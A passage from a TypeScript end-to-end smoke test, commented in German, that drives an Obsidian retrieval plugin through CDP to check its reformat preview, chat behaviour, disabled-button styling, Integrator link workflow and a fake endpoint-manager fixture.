          ? `${panelChips.length} Chips · ${ctxListe.length} contextPaths${chipsGedeckt ? "" : ` — Chips: [${panelChips.join(", ")}] · Trace: [${ctxListe.join(", ")}]`}`
          : `keine Kontext-Chips in 30 s — ${ctxDiagnose}`);

      // (2) Die Endpunkt-Probe „Thinking testen“ ist mit Welle 14 entfallen (Sampling-Profile:
      // die Antwortpruefung und „Letzte Anfrage“ ersetzen sie) — der Punkt, der ihr feature
      // `settings-probe` pruefte, hatte damit keinen Gegenstand mehr und ist gestrichen, nicht
      // als „uebersprungen“ stehen geblieben (ein Skip ohne Gegenstand meldet nichts gemessen).

      // (3) Reformat: das feature traegt die Transform-ID. Ohne sie stehen alle Umformatierungen
      // als ein Topf in der Aufzeichnung, und "welcher Transform frisst mein Budget" ist nicht
      // beantwortbar. Ueber den echten Panel-Knopf, damit die Registry-Verdrahtung mitgeprueft ist.
      const rfBefore = await main.evaluate<number>(`return window.__vaultRagLabSeen.length;`);
      const rfStarted = await main.evaluate<boolean>(`
        const file = app.vault.getMarkdownFiles().find(f => f.stat.size > 400 && f.stat.size < 20000);
        if (!file) return false;
        const leaf = app.workspace.getLeaf(false);
        await leaf.openFile(file, { state: { mode: "source" } });
        await new Promise(r => setTimeout(r, 600));
        // KEIN require("obsidian") — im CDP-Renderer-Kontext existiert der Modul-Loader nicht
        // (Cannot find module 'obsidian'), und getActiveViewOfType braucht die Klasse. Der
        // Workspace haelt den Editor ohnehin direkt.
        const ed = app.workspace.activeEditor?.editor;
        if (!ed) return false;
        // Eine Auswahl herstellen, die der Nutzer auch treffen wuerde: die erste nichtleere Zeile.
        let line = 0;
        while (line < ed.lineCount() && ed.getLine(line).trim().length < 20) line++;
        if (line >= ed.lineCount()) return false;
        ed.setSelection({ line, ch: 0 }, { line, ch: ed.getLine(line).length });
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.captureSelection();
        await app.commands.executeCommandById("vault-retrieval:open-reformat");
        await new Promise(r => setTimeout(r, 800));
        // Gezielt die ZWEITE Gruppe (LLM mit Vorschau). Nicht "der letzte Knopf": das ist der
        // Freitext-Knopf, und der tut ohne Anweisung im Textfeld bewusst nichts (er kehrt bei
        // leerer Anweisung sofort zurueck) — der Pruefpunkt lief damit ins Leere und meldete
        // "Transform lief nicht", was wie ein Verdrahtungsfehler aussah. KEINE Backticks in
        // diesem Kommentar: der ganze Block ist selbst ein Template-String, ein Backtick
        // beendet ihn mitten im Code. Und nicht "der erste": die erste
        // Gruppe ist mechanisch, die ersetzt sofort ohne Modell und ohne Lab-Zeile.
        const nodes = [...document.querySelectorAll(".vault-rag-reformat-group-title, .vault-rag-reformat-btn")];
        let titles = 0;
        const llm = [];
        for (const n of nodes) {
          if (n.classList.contains("vault-rag-reformat-group-title")) { titles++; continue; }
          if (titles === 2 && !n.closest(".vault-rag-reformat-freetext")) llm.push(n);
        }
        window.__vaultRagRfButtons = llm.length;
        // Die Panel-Knoepfe sperrt das disabled-ATTRIBUT, nicht die Klasse is-disabled: die Klassen-
        // pruefung liess gesperrte Knoepfe durch, der Klick lief dann still ins Leere (Welle 14).
        const usable = llm.filter(b => !b.disabled);
        if (!usable.length) return false;
        usable[0].click();
        return true;
      `);
      if (!rfStarted) {
        unmeasured("Reformat meldet sich mit der Transform-ID im feature", "keine geeignete Notiz/Auswahl herstellbar");
      } else {
        await pollUntil(main, `return window.__vaultRagLabSeen.length > ${rfBefore};`, 180_000, 1_000).catch(() => false);
        const rfTrace = await main.evaluate<{ features: string[] }>(`
          return { features: window.__vaultRagLabSeen.slice(${rfBefore}).map(x => x.feature) };
        `);
        const rf = rfTrace.features[rfTrace.features.length - 1] ?? "";
        record("Reformat meldet sich mit der Transform-ID im feature",
          /^reformat:.+/.test(rf), rf ? `feature=${rf}` : "keine Zeile — Transform lief nicht");
        // Modal schliessen, ohne anzuwenden: der Smoke veraendert keine Notiz.
        //
        // `.modal-container` ist Obsidians GETEILTE Region — jedes Plugin haengt seine Modals
        // dort ein. Ungescoped nimmt `querySelectorAll` das erstbeste, also moeglicherweise den
        // Abbrechen-Knopf eines FREMDEN Dialogs, waehrend unsere Vorschau offen stehen bleibt
        // und die nachfolgenden Pruefpunkte verfaelscht. Deshalb erst unser eigenes Modal
        // suchen (`.vault-rag-reformat-preview`) und nur darin klicken; nur wenn es nicht da
        // ist, bleibt Escape als Notausgang. Dach-Befund 2026-08-30 („GUI-Smoke greift geteilte
        // Obsidian-DOM-Regionen"), fuer dieses Repo war es die einzige solche Stelle.
        //
        // Gescoped wird ueber ein KIND, nicht ueber das Modal selbst: `ReformatPreviewModal`
        // setzt keine eigene Klasse auf `modalEl` (gemessen an `src/reformat_preview_modal.ts` —
        // dort tragen nur `.vault-rag-reformat-{label,notice,original,result}` eine). Ein Scope
        // auf eine erfundene Modal-Klasse haette immer leer getroffen und waere still auf den
        // Escape-Zweig gefallen: derselbe Ausgang wie vorher, nur unsichtbar.
        await main.evaluate(`
          const marker = document.querySelector(".vault-rag-reformat-original, .vault-rag-reformat-result");
          const eigenes = marker && (marker.closest(".modal") || marker.closest(".modal-container"));
          const btns = eigenes ? [...eigenes.querySelectorAll("button")] : [];
          const discard = btns.find(b => /verwerf|discard|abbrech|cancel/i.test(b.textContent || ""));
          if (discard) discard.click();
          else document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
          return { eigenes: !!eigenes, discard: !!discard };
        `).catch(() => ({ eigenes: false, discard: false }));
        // Der Aufraeumschritt ist seit 679a9f5 auf das eigene Modal gescoped — ob er trifft, ist
        // aber nur am ERGEBNIS zu sehen: die Vorschau muss danach aus dem DOM sein. Ohne diesen
        // Punkt waere der Fix strukturell belegt („der Aufruf steht jetzt richtig"), nie
        // inhaltlich (LESSONS 2026-09-03, yijing-oracle: den reparierten Pfad einmal betreten).
        const previewGone = await pollUntil(main,
          `return !document.querySelector(".vault-rag-reformat-original, .vault-rag-reformat-result");`,
          5_000, 250).catch(() => false);
        record("Die Reformat-Vorschau ist nach dem Verwerfen geschlossen",
          previewGone === true,
          previewGone ? "kein .vault-rag-reformat-original/-result mehr im DOM" : "Vorschau steht noch — Verwerfen-Knopf nicht im eigenen Modal getroffen?");
      }

      // (4) Lab weg → der Chat laeuft VOLLSTAENDIG durch und meldet nichts. Die Reihenfolge ist
      // bedeutungstragend: erst das Ende des Streams belegen, dann die Abwesenheit pruefen.
      // Andersherum ist der Punkt trivial gruen, weil der Aufruf noch laeuft — genau so war er
      // beim ersten Anlauf falsch gruen (_docs/LESSONS.md, "Ein Pruefpunkt, der Abwesenheit misst").
      await main.evaluate(`
        delete app.plugins.plugins["llm-lab"];
        window.__vaultRagLabBaseline = window.__vaultRagLabSeen.length;
        await app.commands.executeCommandById("vault-retrieval:open-vault-chat");
        await new Promise(r => setTimeout(r, 800));
        await ${NEU_JS}();
        await new Promise(r => setTimeout(r, 400));
        const ta = document.querySelector(".okit-chat-input");
        ta.value = "Antworte mit genau einem Wort: Tschuess.";
        ta.dispatchEvent(new Event("input", { bubbles: true }));
        document.querySelector(".okit-chat-send").click();
      `);
      const offDone = await pollUntil(main,
        FERTIG_JS,
        CHAT_FRIST_MS, 1_000).catch(() => false);
      const offTrace = await main.evaluate<{ added: number }>(`
        return { added: window.__vaultRagLabSeen.length - window.__vaultRagLabBaseline };
      `);
      record("Ohne Lab läuft der Chat vollständig durch und meldet nichts",
        offDone === true && offTrace.added === 0,
        offDone ? `Antwort kam, ${offTrace.added} neue Zeilen` : "Antwort blieb aus — Abwesenheit der Zeile beweist hier NICHTS");
    }

    // --- 7d. Smart Apply: der gesperrte Anwenden-Knopf LIEST sich als gesperrt --------------
    // Gegenprobe-Task vom 2026-08-23, gemessen 2026-09-11: die Klasse `is-disabled` stand am Knopf
    // (ein Unit-Test pinnt sie), aber Obsidians Theme rendert sie auf <button> nicht — opacity 1,
    // cursor default, derselbe Hintergrund wie aktiv. Ein Screenshot zeigte gesperrt und aktiv
    // identisch. Deshalb misst dieser Punkt den COMPUTED STYLE, nicht die Klasse: eine Klasse ohne
    // Regel ist eine Zusage ohne Wirkung. Hergestellt wird der Zustand ueber einen Vorlagen-Ordner,
    // den es nicht gibt (Rangliste leer → keine Vorlage gewaehlt → canRun false).
    {
      const saPre = await main.evaluate<{ enabled: boolean; templateDir: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        return { enabled: !!p.settings.smartApplyEnabled, templateDir: p.settings.templateDir };
      `);
      if (!saPre.enabled) {
        unmeasured("Gesperrter Anwenden-Knopf ist sichtbar gesperrt (nicht nur per Klasse)", "smartApplyEnabled ist aus — Fixture-Einstellungen nicht geladen?");
      } else {
        templateDirRestore = saPre.templateDir;
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.templateDir = "Nix/"; await p.saveSettings(); p.refreshSmartApplyRanking();
          await app.workspace.openLinkText("Notes/Integrator plain.md", "", false);
          await app.commands.executeCommandById("vault-retrieval:smart-apply-active-note");
        `);
        const sa = await pollUntil<{ opacity: string; cursor: string; pe: string; aria: string | null }>(main, `
          const btn = document.querySelector(".vault-rag-sa-run.is-disabled");
          if (!btn) return null;
          const cs = getComputedStyle(btn);
          return { opacity: cs.opacity, cursor: cs.cursor, pe: cs.pointerEvents, aria: btn.getAttribute("aria-disabled") };
        `, 15000, 500);
        // Form UND Cursor, nicht Farbe: opacity < 1 ist die sichtbare Haelfte, pointer-events none die
        // bedienbare, aria-disabled die fuer Screenreader. Alle drei muessen stehen.
        record("Gesperrter Anwenden-Knopf ist sichtbar gesperrt (nicht nur per Klasse)",
          sa !== null && Number(sa.opacity) < 1 && sa.pe === "none" && sa.aria === "true",
          sa ? `opacity ${sa.opacity} · cursor ${sa.cursor} · pointer-events ${sa.pe} · aria-disabled ${sa.aria}` : "kein .vault-rag-sa-run.is-disabled im DOM");
        await main.evaluate(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          p.settings.templateDir = ${JSON.stringify(saPre.templateDir)}; await p.saveSettings(); p.refreshSmartApplyRanking();
        `);
        templateDirRestore = null;
      }
    }

    // --- 7c. Integrator: Vorschlag → Annehmen → Idempotenz → Ablehnen → Frontmatter ---
    // Spec 2026-09-07 §10. Misst die VERDRAHTUNG (main.ts) am laufenden Plugin: dass ein
    // Vorschlag entsteht, dass Annehmen wirklich in die Datei schreibt, dass ein zweites Anwenden
    // die Datei byte-identisch laesst, dass eine Ablehnung beim Neuberechnen haelt, und dass der
    // Frontmatter-Modus nur die `related:`-Zeilen anfasst. Die reinen Haelften sind unit-getestet;
    // ob `acceptLink` den richtigen Schreiber waehlt und der Store gespeichert wird, sieht nur
    // dieser Abschnitt. Der Integrator ist im Fixture eingeschaltet (`integratorEnabled`).
    {
      const PLAIN = "Notes/Integrator plain.md";
      const REL = "Notes/Integrator related.md";
      // Die Tab-Zahl ist KEINE Konstante: Smart Apply ist im Fixture aus, also stehen fuenf Tabs in
      // der Leiste, mit Smart Apply sechs. Gemessen wird deshalb die Tab-LISTE gegen die Panel-Liste
      // des Hubs — Lauf 1 am 2026-09-07 war an einer hart verdrahteten Sechs rot, ohne Befund.
      // Ausgangslage aus dem getrackten Fixture herstellen, nicht aus dem, was der Vault gerade
      // traegt: ein abgebrochener Lauf laesst die Notizen veraendert zurueck, und die Sicherung
      // unten wuerde diesen Stand als „Original" festschreiben (Welle 14: `related:` trug schon
      // einen Eintrag, der Frontmatter-Punkt blieb dauerhaft rot).
      const fixtureNote = (name: string) =>
        readFileSync(join(cwd(), "docs", "images", "fixture", "notes", name), "utf8");
      await main.evaluate(`
        await app.vault.adapter.write(${JSON.stringify(PLAIN)}, ${JSON.stringify(fixtureNote(PLAIN))});
        await app.vault.adapter.write(${JSON.stringify(REL)}, ${JSON.stringify(fixtureNote(REL))});
      `);
      const intPre = await main.evaluate<{ enabled: boolean; tabs: string[]; panels: string[]; plain: string; rel: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const leaf = app.workspace.getLeavesOfType("vault-retrieval-hub")[0];
        return {
          enabled: !!p.settings.integratorEnabled,
          tabs: [...document.querySelectorAll(".okit-hub-tab")].map(t => t.textContent.trim()),
          panels: leaf ? (leaf.view.panels || []).map(x => x.id) : [],
          plain: await app.vault.adapter.read(${JSON.stringify(PLAIN)}),
          rel: await app.vault.adapter.read(${JSON.stringify(REL)}),
        };
      `);
      if (!intPre.enabled) {
        for (const n of INTEGRATOR_PRUEFPUNKTE) unmeasured(n, "integratorEnabled ist aus — Fixture-Einstellungen nicht geladen?");
      } else {
        integratorRestore = { plain: intPre.plain, rel: intPre.rel };
        record("Tab „Integrator“ steht in der Leiste, vor „Umformatieren“",
          intPre.panels.includes("integrator") && intPre.tabs.length === intPre.panels.length
            && intPre.panels.indexOf("integrator") === intPre.panels.indexOf("reformat") - 1,
          `${intPre.tabs.length} Tabs: ${intPre.tabs.join(" · ")}`);

        const proposed = await main.evaluate<{ kind: string; n: number; target: string | null }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const r = await p.proposeFor(${JSON.stringify(PLAIN)});
          const links = r.kind === "proposal" ? r.proposal.links : [];
          return { kind: r.kind, n: links.length, target: links[0]?.path ?? null };
        `);
        record("Kommando-Pfad erzeugt einen Vorschlag für die Fixture-Notiz",
          proposed.kind === "proposal" && proposed.n > 0, `${proposed.kind} · ${proposed.n} Ziele · erstes: ${proposed.target ?? "—"}`);

        if (proposed.target) {
          const target = proposed.target;
          const expectLink = `[[${target.replace(/\.md$/, "")}|${(target.split("/").pop() ?? target).replace(/\.md$/, "")}]]`;
          // Annehmen ueber den Knopf im Panel — der Weg, den der Nutzer geht. Der Tab wird per
          // Kommando geoeffnet; der erste Accept-Knopf gehoert zur Karte der aktiven Notiz, also
          // erst PLAIN oeffnen, damit die Sortierung sie nach oben stellt.
          await main.evaluate(`
            await app.workspace.openLinkText(${JSON.stringify(PLAIN)}, "", false);
            await app.commands.executeCommandById("vault-retrieval:open-integrator");
          `);
          await pollUntil<number>(main, `const n = document.querySelectorAll(".vault-rag-int-accept").length; return n > 0 ? n : null;`, 5000, 250);
          const klickZeit = Date.now();
          const acceptedFirst = await main.evaluate<{ title: string | null }>(`
            const card = document.querySelector(".vault-rag-int-card");
            const btn = card ? card.querySelector(".vault-rag-int-accept") : null;
            const title = card ? card.querySelector(".vault-rag-int-card-title") : null;
            if (btn) btn.click();
            return { title: title ? title.textContent : null };
          `);
          const after1 = await pollUntil<string>(main, `
            const t = await app.vault.adapter.read(${JSON.stringify(PLAIN)});
            return t !== ${JSON.stringify(intPre.plain)} ? t : null;
          `, 5000, 250);
          const frei = await pollUntil<number>(main, PANEL_FREI, 90000, 100);
          const freiNach = frei === null ? "nach 90 s noch beschäftigt" : `Panel frei nach ${Date.now() - klickZeit} ms`;
          const wroteSection = typeof after1 === "string" && after1.startsWith(intPre.plain.replace(/\n+$/, ""))
            && after1.includes("## Verwandte Notizen") && after1.includes(expectLink);
          record("Annehmen im Panel schreibt den Abschnitt mit dem Wikilink in die Datei",
            wroteSection && acceptedFirst.title === "Integrator plain",
            `Karte „${acceptedFirst.title ?? "—"}“ · +${(after1?.length ?? 0) - intPre.plain.length} Bytes · ${expectLink} · ${freiNach}`);

          const again = await main.evaluate<{ ok: boolean; changed?: boolean; reason?: string; text: string }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            const r = await p.applyLinkNow(${JSON.stringify(PLAIN)}, ${JSON.stringify(target)});
            return { ...r, text: await app.vault.adapter.read(${JSON.stringify(PLAIN)}) };
          `);
          record("Zweites Anwenden desselben Ziels lässt die Datei byte-identisch",
            again.ok && again.changed === false && again.text === after1,
            `changed=${String(again.changed)} · ${again.text === after1 ? "Bytes gleich" : "Bytes VERSCHIEDEN"}`);
        } else {
          record("Annehmen im Panel schreibt den Abschnitt mit dem Wikilink in die Datei", false, "kein Ziel vorgeschlagen");
          record("Zweites Anwenden desselben Ziels lässt die Datei byte-identisch", false, "kein Ziel vorgeschlagen");
        }

        // Ablehnen: das erste verbleibende Ziel ablehnen, neu berechnen, es darf nicht wiederkommen.
        const rejected = await main.evaluate<{ before: number; after: number; has: boolean; tgt: string | null }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const cur = p.integratorStore.get(${JSON.stringify(PLAIN)});
          if (!cur || cur.links.length === 0) return { before: 0, after: 0, has: false, tgt: null };
          const tgt = cur.links[0].path;
          p.integratorStore.resolve(${JSON.stringify(PLAIN)}, tgt, "rejected");
          const r = await p.proposeFor(${JSON.stringify(PLAIN)});
          const links = r.kind === "proposal" ? r.proposal.links.map(l => l.path) : [];
          return { before: cur.links.length, after: links.length, has: links.includes(tgt), tgt };
        `);
        if (rejected.before === 0) unmeasured("Abgelehntes Ziel kommt beim Neuberechnen nicht wieder", "nach dem Annehmen blieb kein weiteres Ziel zum Ablehnen");
        else record("Abgelehntes Ziel kommt beim Neuberechnen nicht wieder", !rejected.has, `${rejected.tgt} · vorher ${rejected.before}, nachher ${rejected.after} Ziele`);

        // Zweiter Klick auf derselben Karte: die Naht acceptLink → updateHash. Ohne sie wäre jeder zweite Klick „veraltet",
        // und „Alle annehmen" lieferte N−1 falsche Warnungen. Gemessen am Panel (Knopf), nicht an applyLinkNow.
        // Der automatische Auslöser (integratorFolders) rechnet nach jedem Schreiben neu und würde den Hash selbst frisch
        // setzen — die Naht bliebe unsichtbar (Mutationsprobe 2026-10-14: updateHash entfernt, Punkt blieb grün). Darum
        // für diesen Abschnitt aus; der Wert steht danach wieder da.
        const foldersGesichert = await main.evaluate<string[]>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const f = [...p.settings.integratorFolders]; p.settings.integratorFolders = []; return f;
        `);
        const zweiter = await main.evaluate<{ links: number }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          // Frisch aus dem Fixture: sonst sind Ziele der Karte schon im Text (die Karte rechnet mit dem Link-Stand des
          // Metadaten-Caches), der Klick schreibt nichts, und der zweite Klick prüft den Hash nicht gegen einen neuen Text.
          await app.vault.adapter.write(${JSON.stringify(PLAIN)}, ${JSON.stringify(fixtureNote(PLAIN))});
          await new Promise(r => setTimeout(r, 1200));
          await app.workspace.openLinkText(${JSON.stringify(PLAIN)}, "", false);
          await p.proposeFor(${JSON.stringify(PLAIN)});
          await app.commands.executeCommandById("vault-retrieval:open-integrator");
          const cur = p.integratorStore.get(${JSON.stringify(PLAIN)});
          return { links: cur ? cur.links.length : 0 };
        `);
        if (zweiter.links < 2) {
          unmeasured(INTEGRATOR_PRUEFPUNKTE[6]!, `nach Annehmen und Ablehnen blieben ${zweiter.links} Ziele (nötig: 2, zwei Klicks)`);
        } else {
          await pollUntil<number>(main, `const n = document.querySelectorAll(".vault-rag-int-accept").length; return n > 0 ? n : null;`, 5000, 250);
          await pollUntil<number>(main, PANEL_FREI, 20000, 100);
          // ZWEI Klicks hintereinander ohne Neuberechnung dazwischen: der zweite sieht den Text, den der erste geschrieben hat.
          const klick = await main.evaluate<{ before: number; len0: number }>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            const before = p.integratorStore.get(${JSON.stringify(PLAIN)}).links.length;
            const len0 = (await app.vault.adapter.read(${JSON.stringify(PLAIN)})).length;
            document.querySelector(".vault-rag-int-card .vault-rag-int-accept").click();
            return { before, len0 };
          `);
          // Mit dem letzten Ziel verschwindet die ganze Karte aus dem Speicher: keine Karte heißt 0 übrig, nicht „nichts geschehen“ (2026-12-25: 3 statt 5 Ziele, beide Klicks griffen, der Punkt war rot).
          const UEBRIG = `const cur = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].integratorStore.get(${JSON.stringify(PLAIN)}), uebrig = cur ? cur.links.length : 0;`;
          const erst = await pollUntil<number>(main, `${UEBRIG} return uebrig < ${klick.before} ? uebrig + 1 : null;`, 5000, 250);
          const len1 = await main.evaluate<number>(`return (await app.vault.adapter.read(${JSON.stringify(PLAIN)})).length;`);
          // Erst klicken, wenn das Panel die erste Aktion beendet hat: der Knopf ist bis dahin gesperrt, ein Mensch kann ihn nicht druecken.
          const zweitBereit = await pollUntil<number>(main, PANEL_FREI, 20000, 100);
          await main.evaluate(`document.querySelector(".vault-rag-int-card .vault-rag-int-accept")?.click(); return true;`);
          const nach = await pollUntil<{ links: number; stale: boolean; staleEl: boolean }>(main, `
            ${UEBRIG}
            return uebrig < ${klick.before - 1} ? { links: uebrig, stale: cur ? cur.stale : false, staleEl: !!document.querySelector(".vault-rag-int-stale") } : null;
          `, 5000, 250);
          await pollUntil<number>(main, PANEL_FREI, 20000, 100);
          const stand = await main.evaluate<{ len2: number; uebrig: number; meldungen: string[] }>(`
            ${UEBRIG}
            return { len2: (await app.vault.adapter.read(${JSON.stringify(PLAIN)})).length, uebrig, meldungen: [...document.querySelectorAll(".notice")].map((n) => n.textContent.trim().slice(0, 120)) };
          `);
          const verlauf = `Text ${klick.len0} → ${len1} → ${stand.len2} Zeichen · Ziele ${klick.before} → `;
          record(INTEGRATOR_PRUEFPUNKTE[6]!, erst !== null && zweitBereit !== null && !!nach && !nach.stale && !nach.staleEl && len1 > klick.len0 && stand.len2 > len1,
            nach ? `${verlauf}${klick.before - 1} → ${nach.links} · stale=${String(nach.stale)} · Stale-Hinweis ${nach.staleEl ? "DA" : "fehlt (richtig)"}`
              : `der zweite Klick änderte nichts: ${verlauf}${stand.uebrig} · erster Klick ${erst === null ? "ohne Wirkung" : "griff"} · Meldungen: ${stand.meldungen.join(" | ") || "keine"}`);

          // Hotkey-Commands über die Palette (executeCommandById): erst ablehnen, dann annehmen — beide an der aktiven Notiz.
          const hk = await main.evaluate<Record<string, unknown>>(`
            const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
            await app.workspace.openLinkText(${JSON.stringify(PLAIN)}, "", false);
            // frischer Stand (der Text hat sich durch die Klicks geändert) mit weitem Netz, damit zwei Ziele da sind
            const keep = { k: p.settings.linkK, m: p.settings.linkMinSim };
            p.settings.linkK = 20; p.settings.linkMinSim = 0;
            try { await p.proposeFor(${JSON.stringify(PLAIN)}); } finally { p.settings.linkK = keep.k; p.settings.linkMinSim = keep.m; }
            const c0 = p.integratorStore.get(${JSON.stringify(PLAIN)});
            if (!c0 || c0.links.length < 2) return { first: null, second: null, rejectedOk: false, written: false, zuWenig: c0 ? c0.links.length : 0 };
            const first = c0.links[0].path;
            await app.commands.executeCommandById("vault-retrieval:integrator-reject-next");
            const c1 = p.integratorStore.get(${JSON.stringify(PLAIN)});
            const rejectedOk = p.integratorStore.rejectedFor(${JSON.stringify(PLAIN)}).has(first) && (!c1 || !c1.links.some(l => l.path === first));
            const second = c1 ? c1.links[0].path : null;
            const textBefore = await app.vault.adapter.read(${JSON.stringify(PLAIN)});
            await app.commands.executeCommandById("vault-retrieval:integrator-accept-next");
            // Die Notiz ist im Editor offen: der Link steht erst dort, die Platte folgt mit Obsidians verzögertem Speichern (rund 2 s), acceptLink wartet darauf bis zu 3 s.
            const base = second ? second.replace(/\.md$/, "") : "";
            const t0 = Date.now();
            let textAfter = textBefore, imEditor = false, aufPlatte = null;
            while (Date.now() - t0 < 6000) {
              const ed = app.workspace.getLeavesOfType("markdown").map(l => l.view).find(v => v.file && v.file.path === ${JSON.stringify(PLAIN)});
              imEditor = !!(ed && ed.editor && ed.editor.getValue().includes("[[" + base));
              textAfter = await app.vault.adapter.read(${JSON.stringify(PLAIN)});
              if (textAfter !== textBefore && textAfter.includes("[[" + base)) { aufPlatte = Date.now() - t0; break; }
              await new Promise(r => setTimeout(r, 100));
            }
            return { first, second, rejectedOk, imEditor, aufPlatteNachMs: aufPlatte, written: !!second && aufPlatte !== null };
          `);
          if (hk.zuWenig !== undefined) unmeasured(INTEGRATOR_PRUEFPUNKTE[7]!, `nach dem Neuberechnen ${String(hk.zuWenig)} Ziele (nötig: 2, Ablehnen und Annehmen)`);
          else record(INTEGRATOR_PRUEFPUNKTE[7]!, hk.rejectedOk === true && hk.written === true,
            `abgelehnt ${String(hk.first)}: ${String(hk.rejectedOk)} · angenommen ${String(hk.second)}: ${String(hk.written)} (im Editor: ${String(hk.imEditor)} · auf der Platte nach ${String(hk.aufPlatteNachMs)} ms)`);
        }

        await main.evaluate(`app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.integratorFolders = ${JSON.stringify(foldersGesichert)};`);

        // Frontmatter-Modus an der Notiz mit `related: []` — nur diese Zeilen duerfen sich aendern.
        const fm = await main.evaluate<{ ok: boolean; detail: string; text: string }>(`
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const saved = p.settings.linkTarget;
          p.settings.linkTarget = "frontmatter"; await p.saveSettings();
          try {
            const r = await p.proposeFor(${JSON.stringify(REL)});
            if (r.kind !== "proposal") return { ok: false, detail: "proposeFor: " + r.kind, text: "" };
            const a = await p.acceptLink(${JSON.stringify(REL)}, r.proposal.links[0].path);
            return { ok: a.kind === "written", detail: "acceptLink: " + a.kind + (a.reason ? " " + a.reason : ""), text: await app.vault.adapter.read(${JSON.stringify(REL)}) };
          } finally { p.settings.linkTarget = saved; await p.saveSettings(); }
        `);
        const fmHead = fm.text.split("\n").slice(0, 6);
        const fmOk = fm.ok
          && fmHead[0] === "---" && fmHead[1] === "title: Integrator related" && fmHead[2] === "related:"
          && /^  - "\[\[[^\]]+\]\]"$/.test(fmHead[3] ?? "") && fmHead[4] === "tags: [fixture]" && fmHead[5] === "---"
          && fm.text.slice(fm.text.indexOf("\n---\n") + 5) === intPre.rel.slice(intPre.rel.indexOf("\n---\n") + 5);
        record("Frontmatter-Modus: related: [] wird zur Blockliste, Rest byte-identisch",
          fmOk, `${fm.detail} · ${fmHead.join(" ⏎ ")}`);
      }
    }

    // --- 9. Endpunkte vom LLM Endpoint Manager (Welle 8) --------------------
    // Ein FAKE-Manager (findEndpointManager prueft nur die Form, nicht die Herkunft) traegt fuer
    // BEIDE Rollen einen Endpunkt. `config.model` ist absichtlich gesetzt und gleich dem
    // defaultModel — der echte Manager tut das (lingotuner-Fund C1): wer `config.model` statt des
    // aufgeloesten Modells uebernimmt, ueberschreibt die Nutzerwahl. Der Embedding-Endpunkt traegt
    // ein FREMDES Modell: das ist der Rand aus der Task „Kein Endpunkt als aktiv markiert, wenn
    // keiner zum Index-Modell passt" — der Modell-Guard muss auch fuer den Manager-Endpunkt gelten.
    // Der lokale Endpunkt der Fixture ist erreichbar; der Manager-Endpunkt zeigt bewusst auf
    // dieselbe URL, unterscheidbar bleibt er ueber Modell und Schluessel (nie ueber die URL).
    const mgrPre = await main.evaluate<{ ok: boolean; reason?: string }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      if (!p.settings.chatEndpoints[0]?.url || !p.settings.embeddingEndpoints[0]?.url) return { ok: false, reason: "keine lokalen Endpunkte in der Fixture" };
      if (app.plugins.plugins[${JSON.stringify(MGR)}]) return { ok: false, reason: "ein echter Endpoint Manager ist installiert — der Smoke haengt keinen Fake daneben" };
      return { ok: true };
    `);
    if (!mgrPre.ok) {
      for (const n of MGR_PUNKTE) unmeasured(n, mgrPre.reason ?? "Voraussetzung fehlt");
    } else {
      const mgrLocal = await main.evaluate<{ chatUrl: string; embUrl: string; chatModel: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        return { chatUrl: p.settings.chatEndpoints[0].url, embUrl: p.settings.embeddingEndpoints[0].url, chatModel: p.settings.chatEndpoints[0].model || "" };
      `);
      try {
        // Fake-Manager aus der zentralen Brücke: beide Rollen, `config.model` = Standardmodell (wie der echte Manager,
        // lingotuner-Fund C1), der Schlüssel kommt in `resolve().config.apiKey` zurück; `caller` im Aufrufmitschnitt.
        // Gegenprobe VOR dem Einbau: ohne Manager darf die Zeile des Bausteins nicht stehen, die lokalen Zeilen schon.
        const ohneMgr = await liesManagerSicht(main, port, vault);
        const fakeOpts = {
          pluginId: MGR,
          endpunkte: [
            { id: "w8-chat", label: "w8-chat", url: mgrLocal.chatUrl, models: [MGR_MODEL], defaultModel: MGR_MODEL, capabilities: ["chat" as const], apiKey: "w8-schluessel", configModel: "default" as const },
            { id: "w8-embedding", label: "w8-embedding", url: mgrLocal.embUrl, models: [MGR_EMB_MODEL], defaultModel: MGR_EMB_MODEL, capabilities: ["embedding" as const], apiKey: "w8-schluessel", configModel: "default" as const },
          ],
        };
        // Offenes Einstellungs-Fenster: Manager einhängen, das Fenster bleibt offen, nur der Tab wechselt weg und zurück.
        // Regressionswächter, KEIN Beleg für `installTabRefreshOnOpen`: Mutationsprobe 2026-10-14 (Hook ausgebaut) blieb
        // grün, Obsidian 1.14.4 zeichnet den Tab beim Zurückwechseln auch ohne den Hook neu (die Messung von yijing-oracle
        // stammt von 1.14.2). Einen Event gibt es dafuer nicht: ohne Manager beim Start ist das `changed`-Abo ein No-op
        // (Kit `onEndpointManagerChanged`). Danach wieder entfernen.
        // Gegenprobe im selben Zug: vor dem Einhängen steht keine Bausteinzeile, nach dem Entfernen wieder die lokalen Zeilen.
        const lesen = `return { baustein: [...document.querySelectorAll(".setting-item-name")].some((e) => /come from the LLM Endpoint Manager|kommen vom LLM Endpoint Manager/.test(e.textContent ?? "")), rows: document.querySelectorAll(".okit-ep-row").length };`;
        await schliesseEinstellungen(main);
        await openSettings(main);
        const offen = await attachTo("settings", port, vault);
        if (!offen) unmeasured(MGR_PUNKTE[6]!, "Einstellungs-Fenster nicht erreichbar");
        else {
          try {
            const vorher = await offen.evaluate<{ baustein: boolean; rows: number }>(lesen);
